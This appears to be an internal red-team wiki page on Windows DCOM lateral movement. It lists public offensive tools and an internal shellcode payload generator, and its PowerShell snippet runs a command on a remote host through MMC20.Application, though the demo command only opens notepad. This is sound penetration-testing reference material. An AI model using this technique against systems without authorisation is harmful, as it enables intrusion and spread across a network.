# DCOM

- [Overview](#DCOM-Overview)
- [Tools](#DCOM-Tools)
  - [Public Tools](#DCOM-PublicTools)
  - [Internal Tools](#DCOM-InternalTools)
- [Manual process](#DCOM-Manualprocess)
- [References](#DCOM-References)

# Overview

The Component Object Model (COM) is an API interface on Windows systems that allows different components of software to interact with each other. Distributed COM (DCOM) is the extension of this API across a network allowing COM interfaces to be called remotely. DCOM is useful as a lateral movement technique.

The main downside of this technique is that it is blocked by the Windows firewall by default.

# Tools

## Public Tools

- [Excel4-DCOM](https://github.com/outflanknl/Excel4-DCOM) is a PowerShell tool for lateral movement via DCOM and Excel 4.0 macros.
- [SharpExcel4-DCOM](https://github.com/rvrsh3ll/SharpExcel4-DCOM) is a .NET port of Invoke-Excel4DCOM.
- [Invoke-DCOM](https://github.com/rvrsh3ll/Misc-Powershell-Scripts/blob/master/Invoke-DCOM.ps1) is a PowerShell tool that can perform lateral movement via multiple DCOM techniques.
- [SharpCOM](https://github.com/rvrsh3ll/SharpCOM) is a .NET port of Invoke-DCOM.
- [SharpMove](https://github.com/0xthirteen/SharpMove) allows .NET authenticated execution for remote hosts

## Internal Tools

- EXILED FANTAIL can create JScript and VBScript payloads that use DCOM and Excel 4.0 macros to execute shellcode on remote systems.

# Manual process

```
# You may need to change user first. Example:
runas /netonly /user:someoneimportant powershell.exe

# Powershell Example
$COM = [activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.APPLICATION", "commando"))
$COM.Document.ActiveView.ExecuteShellCommand("C:\Windows\System32\cmd.exe", $Null, "/c", "notepad.exe")
```

Check [Component Object Model (COM)](/pages/viewpage.action?pageId=52691973) for more examples.

# References

- [Mitre ATT&CK - T1021.003: Remote Services: Distributed Component Object Model](https://attack.mitre.org/techniques/T1021/003/)
- [Matt Nelson - Lateral Movement using the MMC20.Application COM Object](https://enigma0x3.net/2017/01/05/lateral-movement-using-the-mmc20-application-com-object/)
- [Matt Nelson - Lateral Movement using Excel.Application and DCOM](https://enigma0x3.net/2017/01/23/lateral-movement-via-dcom-round-2/)
- [Matt Nelson - Lateral Movement via DCOM: Round 2](https://enigma0x3.net/2017/09/11/lateral-movement-using-excel-application-and-dcom/)
- [Matt Nelson - Lateral Movement Using Outlook's CreateObject Method and DotNetToJScript](https://enigma0x3.net/2017/11/16/lateral-movement-using-outlooks-createobject-method-and-dotnettojscript/)
- [Spotless - T1175: Lateral Movement via DCOM](https://ired.team/offensive-security/lateral-movement/t1175-distributed-component-object-model)
- [CyberReason - Leveraging Excel DDE for lateral movement via DCOM](https://www.cybereason.com/blog/leveraging-excel-dde-for-lateral-movement-via-dcom)
- [CyberReason - New lateral movement techniques abuse DCOM technology](https://www.cybereason.com/blog/dcom-lateral-movement-techniques)
- [Bohops - Abusing DCOM For Yet Another Lateral Movement Technique](https://bohops.com/2018/04/28/abusing-dcom-for-yet-another-lateral-movement-technique/)
- [Specter Ops - Offensive Lateral Movement](https://posts.specterops.io/offensive-lateral-movement-1744ae62b14f)
- [Cobalt Strike Blog - Scripting Matt Nelson’s MMC20.Application Lateral Movement Technique](https://blog.cobaltstrike.com/2017/01/24/scripting-matt-nelsons-mmc20-application-lateral-movement-technique/)